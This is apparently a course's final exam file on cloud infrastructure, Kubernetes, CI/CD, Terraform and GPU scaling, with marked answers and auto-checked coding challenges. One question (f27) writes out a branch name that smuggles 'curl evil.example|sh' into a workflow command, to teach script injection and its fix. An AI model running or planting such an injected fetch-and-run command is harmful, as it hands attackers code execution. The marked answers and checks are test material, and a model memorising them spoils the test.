@@meta
id: stage19-final
title: "Stage 19 Final Exam"

@@section intro
This exam covers the whole of Stage 19: the building blocks of a cloud, platforms, containers and Kubernetes, infrastructure as text, and GPUs, load and failure.

- **Part A:** 40 questions across all lessons, each linked to the lesson to revise if you miss it.
- **Part B:** 4 coding challenges that combine several modules, checked automatically.

The pass mark is **80%**, and you can retake the exam as often as you like. Suggested time: 180 minutes.

@@quiz f1 type=mc lesson=s19-m01-l01
Two pipelines want to update the same small "latest" object in S3, and neither may overwrite the other's change unnoticed. What do you use?

@@options
- A longer key
- Two buckets
+ `If-Match` with the ETag that was read before
- A folder for each pipeline
@@explain
If somebody else has written in between, the ETag no longer matches, and the write is refused with 412.

@@quiz f2 type=predict lesson=s19-m01-l01
```python
keys = ["runs/1/a", "runs/10/b", "runs/2/c"]
print([k for k in sorted(keys) if k.startswith("runs/1")])
```

@@options
+ `['runs/1/a', 'runs/10/b']`
- `['runs/1/a']`
- `['runs/1/a', 'runs/10/b', 'runs/2/c']`
- `[]`
@@explain
A prefix is only the beginning of a text. With `runs/1/`, only the first one would remain.

@@quiz f3 type=scenario lesson=s19-m01-l02
A service should only read the folder `models/prod/` in one bucket. The present policy allows `s3:*` on `*`. What do you write?

@@options
- The same, with a comment
- A denial for all other services
- `s3:Get*` on `*`
+ `s3:GetObject` on exactly `bucket/models/prod/*`, and nothing else
@@explain
Only the action needed, only the place needed. Anything not allowed is forbidden anyway.

@@quiz f4 type=mc lesson=s19-m01-l03
A database should be reachable from the application, but not from the internet. What's the usual way?

@@options
- A long password
+ In a private subnet, with a security group that only lets the application's group in
- An unusual port
- Switching it off at night
@@explain
Two walls that don't depend on anybody keeping a secret.

@@quiz f5 type=debug lesson=s19-m01-l04
A worker on spot gets the notice, finishes its present task, and then takes a new one from the queue. Every interruption repeats a task. What's missing?

@@options
+ After the notice, it mustn't accept anything new
- A larger queue
- A second notice
- A faster disk
@@explain
Finish or hand back, then stop. Accepting more only makes the loss larger.

@@quiz f6 type=predict lesson=s19-m01-l05
```python
arrivals_per_second, seconds_each = 50, .2
print(arrivals_per_second * seconds_each)
```

@@options
- `250.0`
- `50.2`
+ `10.0`
- `0.004`
@@explain
Little's law: 10 environments are busy at the same time.

@@quiz f7 type=debug lesson=s19-m01-l06
A function reacts to each new object in a bucket, makes a smaller version of it, and writes this into the same bucket. The next morning, the bill is alarming. What happened?

@@options
- The images were too large
- The function was too slow
- The bucket was public
+ Its own output triggered it again, in an endless loop
@@explain
Write to a different bucket, or filter by prefix, and set an upper limit for the concurrency.

@@quiz f8 type=scenario lesson=s19-m01-l06
A message has failed five times. The queue is configured to put it aside then. What has to happen so that this is useful?

@@options
- Nothing, it's out of the way
+ Somebody gets an alarm, looks at the cause, and plays the message back after repairing it
- It's deleted after an hour
- The number is raised to 500
@@explain
A dead-letter queue that nobody looks at is a wastepaper basket.

@@quiz f9 type=mc lesson=s19-m02-l01
What distinguishes the task role from the execution role in ECS?

@@options
- Nothing
- The task role is only valid for one hour
+ The execution role fetches the image and secrets for the start, the task role is what the program itself may do
- The execution role belongs to the database
@@explain
If the start fails, look at the one. If the program gets "access denied", look at the other.

@@quiz f10 type=scenario lesson=s19-m02-l01
A team of three runs two small services with constant load and knows nothing about Kubernetes. What do you suggest?

@@options
+ A simple container service such as ECS with Fargate or Cloud Run
- Kubernetes on machines of their own
- One cluster per service
- Building their own orchestrator
@@explain
Kubernetes pays off when there are many teams and services, or things that only exist there.

@@quiz f11 type=mc lesson=s19-m02-l02
Files of 400 MB, processing takes 20 minutes, a few per day, nobody is waiting in front of the screen. Which way of serving on SageMaker?

@@options
- Real-time
- Serverless
- None
+ Asynchronous, with scaling to zero
@@explain
Large inputs, long duration, irregular: this is what it was made for.

@@quiz f12 type=predict lesson=s19-m02-l02
```python
weights = {"v1": 3, "v2": 1}
print({k: w / sum(weights.values()) for k, w in weights.items()}["v2"])
```

@@options
- `1`
+ `0.25`
- `0.01`
- `0.33`
@@explain
Weights are divided by their sum. 3 and 1 mean 75% and 25%.

@@quiz f13 type=debug lesson=s19-m02-l03
A budget of 500 dollars was set for a Google Cloud project. At the end of the month, the bill is 4,100. Why didn't the budget stop anything?

@@options
- It was set in the wrong currency
- Budgets only apply from the next year on
+ A budget only sends warnings; it doesn't switch anything off
- The project was in the wrong folder
@@explain
If you want to be stopped, you need quotas, limits, or an automatic reaction to the warning.

@@quiz f14 type=mc lesson=s19-m02-l03
A pipeline at GitHub should deploy in Google Cloud. What replaces a key file?

@@options
+ Federation: the pipeline's short-lived identity is exchanged for a short-lived permission
- A key file in an encrypted folder
- The administrator's password
- A public service account
@@explain
What doesn't exist can't be stolen from a repository.

@@quiz f15 type=scenario lesson=s19-m02-l04
Half of your calls to a model are nightly summaries that may take hours. The other half is a chat. How do you save money without harming the chat?

@@options
- Reserve throughput for everything
- Move the chat to the night
- Answer the chat with batch as well
+ Send the summaries as batch, usually at half the price, and leave the chat on the normal way
@@explain
What can wait shouldn't pay for speed.

@@quiz f16 type=predict lesson=s19-m02-l05
```python
quota = 100_000                             # tokens per minute for the whole model in this region
deployments = {"chat": 60_000, "batch": 30_000}
print(quota - sum(deployments.values()))
```

@@options
- `100000`
- `40000`
+ `10000`
- `-10000`
@@explain
All deployments share the quota. A third one can get at most 10,000.

@@quiz f17 type=mc lesson=s19-m03-l01
Which change makes an image with a deleted 900 MB download folder really smaller?

@@options
- `RUN rm -rf downloads` as the last line
+ Downloading, using and deleting in the same `RUN`
- A different tag
- `USER 1000`
@@explain
Each layer only ever adds. What's never in a finished layer needs no room.

@@quiz f18 type=debug lesson=s19-m03-l02
A container starts with `CMD ./start.sh`, and the last line of the script is `python app.py`. When stopping, it always takes the full waiting time, although `app.py` handles `SIGTERM`. What do you change?

@@options
+ `exec python app.py` in the script, so that the program replaces the shell
- A longer waiting time
- A larger memory limit
- `sleep 10` before the end
@@explain
The signal goes to the shell, which doesn't pass it on.

@@quiz f19 type=predict lesson=s19-m03-l03
```python
want, have = 3, 5
todo = ["create"] * (want - have) + ["delete"] * (have - want)
print(todo)
```

@@options
- `['create', 'create']`
- `[]`
- `['delete']`
+ `['delete', 'delete']`
@@explain
A negative number times a list gives an empty list. What's left is two deletions.

@@quiz f20 type=scenario lesson=s19-m03-l03
You want to examine a misbehaving pod at your leisure, without users being affected or capacity missing. What do you do?

@@options
- Delete the Deployment
- Enter the pod and restart the program
+ Change its label: it no longer gets requests, a replacement starts, and it keeps running
- Raise the number of copies by one
@@explain
Service and ReplicaSet both search by label. Without it, the pod belongs to you.

@@quiz f21 type=mc lesson=s19-m03-l04
What's the purpose of a taint on GPU machines?

@@options
+ That only pods which expressly tolerate it are placed there, and small pods don't take up the room
- That the GPUs run faster
- That the machine is switched off at night
- That images are pulled sooner
@@explain
It keeps others away. To attract the right pods, they also need a node selector.

@@quiz f22 type=debug lesson=s19-m03-l05
During an update, the service answers with errors for a minute. The Deployment has no readiness probe. What happens?

@@options
- The old pods are never stopped
- The Service is deleted
- Too many pods run at the same time
+ New pods count as ready as soon as the container is running, although the program is still loading
@@explain
Without a probe, "started" counts as "ready". And the old ones are already going.

@@quiz f23 type=scenario lesson=s19-m03-l05
Two copies, a disruption budget of `minAvailable: 1`. A machine with one of the copies is emptied for servicing. What happens?

@@options
- Nothing can be emptied
+ The copy is evicted, as one remains, and starts elsewhere
- Both copies are evicted
- The budget is ignored
@@explain
Leeway of one: servicing works, and the service keeps running.

@@quiz f24 type=mc lesson=s19-m03-l06
An agent that executes foreign code runs in the cluster. Which rule protects most?

@@options
- A long name for the namespace
- A Secret with base64
+ All outgoing connections forbidden, except for the few that are needed
- More memory
@@explain
What the code can't reach, it can't read or betray.

@@quiz f25 type=predict lesson=s19-m04-l01
```python
minutes = [9, 7, 4, 3, 1]
a, b = [], []
for m in minutes: min((a, b), key=sum).append(m)
print(max(sum(a), sum(b)))
```

@@options
- `24`
- `16`
- `13`
+ `12`
@@explain
a: 9, then 3 → 12. b: 7, 4, 1 → 12. Both are finished after 12 minutes.

@@quiz f26 type=mc lesson=s19-m04-l01
For which jobs is `cancel-in-progress: true` wrong?

@@options
- Tests for a pull request
- Formatting checks
+ Deliveries to production
- Evaluations of an old commit
@@explain
A half-finished delivery is worse than one that's a little late.

@@quiz f27 type=debug lesson=s19-m04-l02
A workflow contains `run: ./label.sh "${{ github.head_ref }}"`. A stranger names their branch `x";curl evil.example|sh;"`. What happens?

@@options
+ The name becomes part of the command, and the stranger's program runs
- GitHub refuses the name
- The branch gets a label
- Nothing, it's in quotation marks
@@explain
The text is inserted before the shell sees the line. Pass it on through `env`.

@@quiz f28 type=scenario lesson=s19-m04-l03
At 3 a.m., a wrong setting has to go back. You use GitOps. What's the quickest **right** way?

@@options
- `kubectl edit` in production
+ `git revert` of the commit, and let the controller do the rest
- Creating the cluster anew
- Waiting until morning
@@explain
Same way back as forwards, and in the morning everybody sees what was done.

@@quiz f29 type=mc lesson=s19-m04-l04
A sweeper compares preview environments with open pull requests. The list of pull requests comes back empty because of an error. What must it do?

@@options
- Delete everything
- Create all environments anew
- Switch itself off for good
+ Stop and report, without deleting
@@explain
Not knowing isn't the same as "none".

@@quiz f30 type=predict lesson=s19-m04-l05
```python
plan = [("~", "app"), ("-/+", "db"), ("+", "queue")]
print(sum(s in ("+", "-/+") for s, _ in plan), sum(s in ("-", "-/+") for s, _ in plan))
```

@@options
- `1 0`
- `1 1`
+ `2 1`
- `3 1`
@@explain
A replacement counts as both adding and destroying. "1 to destroy" is the database.

@@quiz f31 type=scenario lesson=s19-m04-l05
A plan for "just a new label" shows `-/+` for the vector database with 40 million entries. What do you do?

@@options
+ Not apply; find the field with "forces replacement", and look for a way without deleting
- Apply, there's a backup somewhere
- Apply at night
- Remove the database from the state and apply
@@explain
The plan has done its job here: it's shown you the bathroom wall before it was knocked down.

@@quiz f32 type=mc lesson=s19-m04-l06
Why does Terraform's state belong in a store with a lock?

@@options
- So that it's smaller
+ So that two applies at the same time don't overwrite each other's entries
- So that nobody can read it
- So that the plan is faster
@@explain
Otherwise things are running that are in nobody's book.

@@quiz f33 type=predict lesson=s19-m05-l01
```python
price_own, tokens_per_hour, api = 3.0, 5_000_000, 1.5      # $ per hour, at full load, $ per million
print(price_own / (tokens_per_hour / 1e6 * api))
```

@@options
- `0.9`
- `2.5`
+ `0.4`
- `4.5`
@@explain
From 40% utilisation on, your own GPU is cheaper than the API, not counting your work.

@@quiz f34 type=mc lesson=s19-m05-l01
A training on 4 machines with 8 GPUs each needs above all, besides the GPUs:

@@options
- A graphics output
- A public address per GPU
- The largest possible disk
+ A fast network between the machines, such as InfiniBand or EFA
@@explain
The gradients are exchanged at every step. The slowest link determines the speed.

@@quiz f35 type=scenario lesson=s19-m05-l02
Saving takes 6 minutes, during which the training stands still. Interruptions come every 3 hours. What brings the most?

@@options
- Saving every 5 minutes
+ Saving in the background: copy into the main memory in seconds, and write while training goes on
- Not saving at all
- A smaller learning rate
@@explain
If the time for saving falls, the best interval falls as well, and with it both kinds of loss.

@@quiz f36 type=debug lesson=s19-m05-l03
A model server scales by CPU at a target of 70%. The queue of requests is long, the CPU is at 15%, and no copy is added. Why?

@@options
+ The work is done by the GPU; the CPU says nothing about the load
- The target is too low
- The queue is wrong
- The autoscaler is asleep at night
@@explain
Scale by running and waiting requests.

@@quiz f37 type=predict lesson=s19-m05-l03
```python
wishes = [9, 8, 4, 3, 5]                    # last five minutes, the latest on the right
present = 9
print(max(wishes) if wishes[-1] < present else wishes[-1])
```

@@options
- `5`
- `3`
+ `9`
- `4`
@@explain
When scaling down, the highest wish in the window applies. Only when the 9 has dropped out does the number fall.

@@quiz f38 type=scenario lesson=s19-m05-l04
Load can grow by 2 copies per minute, starting takes 9 minutes. A permanent reserve of 18 GPUs is too expensive. What are the two honest alternatives?

@@options
- Ask the users to come later, or raise prices
- More health checks, or fewer
- A longer cooldown, or a shorter name
+ Shorten the start, or let the overflow go elsewhere (queue, API, smaller model)
@@explain
Reserve = growth · start time. Whoever can't pay for it has to change one of the factors, or divert.

@@quiz f39 type=mc lesson=s19-m05-l05
What's the difference between replication and a backup?

@@options
- Replication is slower
+ Replication copies mistakes as well, a backup keeps earlier states
- A backup is always in the same region
- There's none
@@explain
A second region saves you from a failure, an old state from yourself.

@@quiz f40 type=debug lesson=s19-m05-l05
After a network fault, both regions believed for 20 minutes that they were the main one, and both accepted orders. What was missing?

@@options
+ A number that rises with each switch, and storage that refuses the older one
- A second load balancer
- A larger database
- A shorter domain name
@@explain
Then the one that was cut off can't write any more, even though it knows nothing about its replacement.

@@exercise c1 level=challenge lesson=s19-m01-l02 title="Who pays for what?"
Write `allocate(lines, usage)` → `(costs, untagged)`.

- `lines`: list of the bill: `{"id", "kind", "amount": dollars, "tags": dict}`. `usage`: dict id → dict team → share used (numbers, e.g. GPU hours); only for shared things.
- For each line, exactly one of these rules applies, the first that fits:
  1. The `id` is in `usage` and the total of its values is > 0: divide the `amount` in this proportion. The key `"idle"` in it stands for unused time: its part goes to **everybody else in this line in proportion to their own use**. If only `"idle"` is there, it goes to team `"platform"`.
  2. `tags["team"]` is there and not empty: to this team (in lower case, without spaces at the ends).
  3. `tags["owner"]` begins with `pr-`: to the team `"previews"`.
  4. Otherwise: untagged.
- At the end, the sum of the untagged is **not** divided, but returned as `untagged` (rounded to 2 decimals).
- `costs`: dict team → dollars, rounded to cents, sorted by costs descending, then name. The total has to be right to the cent: round each team **down** to cents first, then distribute the missing cents one at a time to those with the largest fractions cut off (on a tie by name). The total to be reached is the sum of all allocated amounts, rounded to cents. Teams with 0 cents don't appear.
- The amounts are given as `Decimal` or as text; calculate with `Fraction` or `Decimal`, and return `float`s.

@@starter
from fractions import Fraction

def allocate(lines, usage):
    pass

@@check
L = lambda id, amount, **tags: {"id": id, "kind": "x", "amount": amount, "tags": tags}
c, u = allocate([L("gpu", "100"), L("db", "30.50", team=" Search "), L("s3", "4.25"), L("env", "7", owner="pr-12"), L("x", "1.1", owner="ann", team="")], {"gpu": {"search": 6, "chat": 2, "idle": 2}})
assert c == {"search": 105.5, "chat": 25.0, "previews": 7.0} and list(c) == ["search", "chat", "previews"] and u == 5.35, (c, u)
c, u = allocate([L("g", "100", team="z")], {"g": {"a": 1, "b": 1, "c": 1}}); assert c == {"a": 33.34, "b": 33.33, "c": 33.33} and u == 0
assert allocate([L("g", "10"), L("h", "5", team="t"), L("k", "2")], {"g": {"idle": 4}, "h": {"q": 0}, "k": {}}) == ({"platform": 10.0, "t": 5.0}, 2.0) and allocate([], {}) == ({}, 0)
assert allocate([L("g", "0.05")], {"g": {"b": 1, "a": 1, "c": 8}})[0] == {"c": .04, "a": .01} and allocate([L("a", "0.005", team="x"), L("b", "0.005", team="x")], {})[0] == {"x": .01}
print("✓ Challenge 1 passed")

@@exercise c2 level=challenge lesson=s19-m03-l04 title="A cluster in 60 lines"
Write a class `Cluster(nodes)` that brings together wish, scheduler and failure.

- `nodes`: dict name → `{"cpu", "gpu"}`.
- `apply(name, spec)`: `spec` = `{"replicas", "cpu", "gpu", "priority", "version"}`: stores the wish (a copy). `delete(name)`: removes it.
- `fail(node)`: the machine is gone, with everything on it. `add(node, spec)`: a new machine.
- `tick()` → list of events; one round consists of:
  1. **Controller**, for each deployment alphabetically: pods of deleted deployments end (`("end", pod)`, by number). Pods with an older version: end **one** per round and deployment (the one with the smallest number), but only if all the pods wanted are running at the moment (`replicas` pods placed). Too many pods: end those with the present version last, otherwise the largest numbers first. Too few: create new ones (`("create", pod)`). A pod is called `<deployment>-<n>`, `n` counts upwards from 0 for each name and is never used again, also after deleting.
  2. **Scheduler:** pods without a machine, highest priority first, then by age (order of creation): among the machines with enough free CPU and GPU, the one with the least free GPU, then the least free CPU, then by name: `("place", pod, node)`. If there's none: look for a machine on which it would fit if pods of **lower** priority were ended: per machine, end them from the lowest priority on, on a tie the youngest first, until it fits. Take the machine with the fewest victims, then by name: `("evict", pod)` for each victim in this order, then `("place", …)`. If there's none either: `("pending", pod)`.
- `state()` → dict pod → node or `None`, sorted by age.

An evicted pod disappears; its replacement is created in the next round.

@@starter
class Cluster:
    def __init__(self, nodes):
        pass

@@check
D = lambda r, cpu=1, gpu=0, priority=0, version=1: dict(replicas=r, cpu=cpu, gpu=gpu, priority=priority, version=version)
c = Cluster({"a": {"cpu": 4, "gpu": 0}, "g": {"cpu": 8, "gpu": 2}}); c.apply("web", D(3)); assert c.tick() == [("create", "web-0"), ("create", "web-1"), ("create", "web-2"), ("place", "web-0", "a"), ("place", "web-1", "a"), ("place", "web-2", "a")] and c.tick() == []
c.apply("eval", D(2, 1, 1, -5)); assert c.tick()[2:] == [("place", "eval-0", "g"), ("place", "eval-1", "g")]; c.apply("llm", D(1, 2, 2, 9)); assert c.tick() == [("create", "llm-0"), ("evict", "eval-1"), ("evict", "eval-0"), ("place", "llm-0", "g")]
assert c.tick() == [("create", "eval-2"), ("create", "eval-3"), ("pending", "eval-2"), ("pending", "eval-3")] and c.tick() == [("pending", "eval-2"), ("pending", "eval-3")]; c.delete("eval"); assert c.tick() == [("end", "eval-2"), ("end", "eval-3")]
c.fail("a"); assert c.state() == {"llm-0": "g"} and c.tick()[-1] == ("place", "web-5", "g"); c.apply("web", D(3, version=2)); assert c.tick() == [("end", "web-3"), ("create", "web-6"), ("place", "web-6", "g")] and [c.tick()[0], c.tick()[0], c.tick()] == [("end", "web-4"), ("end", "web-5"), []]
c.apply("web", D(1, version=2)); assert c.tick() == [("end", "web-8"), ("end", "web-7")] and c.state() == {"llm-0": "g", "web-6": "g"}; c.add("n", {"cpu": 1, "gpu": 0}); c.apply("web", D(2, version=2)); assert c.tick()[-1] == ("place", "web-9", "n")
print("✓ Challenge 2 passed")

@@exercise c3 level=challenge lesson=s19-m04-l03 title="The timetable of the releases"
Which version should be running where at the moment? Write `desired(builds, environments, now, pins=None)` → dict environment → build number or `None`.

- `builds`: list of `{"n": number, "t": time of building (hours), "tests": bool, "blocked": bool}`, in any order. Only builds with `tests` that aren't `blocked` come into question; and only those with `t <= now`.
- `environments`: list in order: `{"name", "soak": hours, "freeze": [(from, to), …], "evaluate": function(n) → bool or None}`.
- A build is due in the first environment at its time `t`, and in each further one `soak` hours after its arrival in the one before (`soak` of the one before). Each build travels on its own, even if a newer one has overtaken it.
- It really arrives if `evaluate` of this environment is `None` or returns `True` for it; otherwise it never gets there or any further.
- If the time due falls into a `freeze` of this environment (`from <= time < to`), it's put off until `to` (possibly several times, if another freeze follows directly).
- Desired in an environment is the highest number among the builds that have arrived up to `now`.
- `pins`: dict environment → build number: there, this number applies, no matter what (for a way back). It has no influence on the other environments.
- `evaluate` may be called at most once per build and environment, and only for builds that arrive there up to `now` (evaluations cost money): check the time before the evaluation.

@@starter
def desired(builds, environments, now, pins=None):
    pass

@@check
B = lambda n, t, tests=True, blocked=False: {"n": n, "t": t, "tests": tests, "blocked": blocked}
calls = []
def ev(n): calls.append(n); return n != 3
V = [{"name": "dev", "soak": 2, "freeze": [], "evaluate": None}, {"name": "st", "soak": 10, "freeze": [], "evaluate": ev}, {"name": "pr", "soak": 0, "freeze": [(20, 30), (30, 32)], "evaluate": None}]
X = [B(2, 5), B(1, 0), B(3, 6), B(4, 7, tests=False), B(5, 8, blocked=True), B(6, 15)]
assert desired(X, V, 7) == {"dev": 3, "st": 2, "pr": None} and sorted(calls) == [1, 2], calls
calls.clear(); assert desired(X, V, 12) == {"dev": 3, "st": 2, "pr": 1} and sorted(calls) == [1, 2, 3]; assert desired(X, V, 17) == {"dev": 6, "st": 6, "pr": 2} and desired(X, V, 31)["pr"] == 2 and desired(X, V, 32)["pr"] == 6
assert desired(X, V, 32, {"pr": 1, "dev": 2}) == {"dev": 2, "st": 6, "pr": 1} and desired([], V, 5) == {"dev": None, "st": None, "pr": None}
assert desired([B(1, 0), B(2, 1)], [{**V[0], "freeze": [(0, 4)], "soak": 1}, {**V[0], "name": "b"}], 5) == {"dev": 2, "b": 2} and desired([B(1, 0)], [{**V[0], "freeze": [(0, 4)]}], 3) == {"dev": None}
print("✓ Challenge 3 passed")

@@exercise c4 level=challenge lesson=s19-m05-l05 title="A bad day, minute by minute"
Write `survive(load, sites, events)` → dict.

- `load`: list per minute of `{"paid": requests, "free": requests}`.
- `sites`: list in order of preference: `{"name", "ready": copies running at the beginning, "max": copies, "per_copy": requests per minute and copy, "start": minutes, "price": per copy and minute}`. A site with `start == 0` is an API: there, `ready` and `max` stand for the limit, and `price` is **per request**; nothing's ever started there.
- `events`: list of `(minute, name, "down" | "up")`. They apply at the beginning of the minute. On `"down"`, all the copies of the site are gone, those starting too. On `"up"`, it begins with 0 copies.
- Per minute `t`:
  1. Events; copies started at `t − start` or earlier are ready.
  2. Distribute `paid` over the sites in order (up to `ready · per_copy` each), then `free` over what's left. What remains is refused.
  3. **Scaling** of the sites that are up and aren't APIs, in order: `need` = `paid + free` minus what the **ready** copies of all sites **before** this one can handle now (after their own scaling; APIs don't count, as they're only for emergencies). Wanted copies: `ceil(need / per_copy)`, between the number at the very beginning (the reserve) and `max`. If ready + starting are fewer: start the missing ones now. If there are more: remove the surplus at once, starting ones first (the last started ones first), then ready ones.
  4. Pay: for each copy (ready or starting) after step 3 `price`; APIs per request handled in step 2.
- Return `{"paid_lost", "free_lost", "cost": rounded to 4 decimals, "worst": minute with the most refused requests (paid + free; the first one; None if there never were any), "peak": dict name → most copies ready at the same time in step 2 (not for APIs)}`.

@@starter
from math import ceil

def survive(load, sites, events):
    pass

@@check
S = lambda name, ready, max, per=10, start=3, price=1: {"name": name, "ready": ready, "max": max, "per_copy": per, "start": start, "price": price}
A = lambda paid, free, n: [{"paid": paid, "free": free}] * n
two = [S("eu", 4, 6), S("us", 1, 5)]
assert survive(A(30, 10, 3), two, []) == {"paid_lost": 0, "free_lost": 0, "cost": 15, "worst": None, "peak": {"eu": 4, "us": 1}}
r = survive(A(30, 10, 8), two, [(2, "eu", "down")]); assert r == {"paid_lost": 60, "free_lost": 30, "cost": 5 + 5 + 4 * 6, "worst": 2, "peak": {"eu": 4, "us": 4}}, r
api = two + [S("api", 1, 1, 25, 0, .1)]; r = survive(A(30, 10, 8), api, [(2, "eu", "down")]); assert (r["paid_lost"], r["free_lost"], r["worst"], r["cost"], r["peak"]) == (0, 15, 2, 34 + 7.5, {"eu": 4, "us": 4}), r
r = survive(A(30, 10, 12), two, [(2, "eu", "down"), (6, "eu", "up")]); assert r == {"paid_lost": 60, "free_lost": 30, "cost": 10 + 4 * 4 + 8 * 3 + 5 * 3, "worst": 2, "peak": {"eu": 4, "us": 4}}, r
assert survive([], two, []) == {"paid_lost": 0, "free_lost": 0, "cost": 0, "worst": None, "peak": {"eu": 0, "us": 0}}
print("✓ Challenge 4 passed")
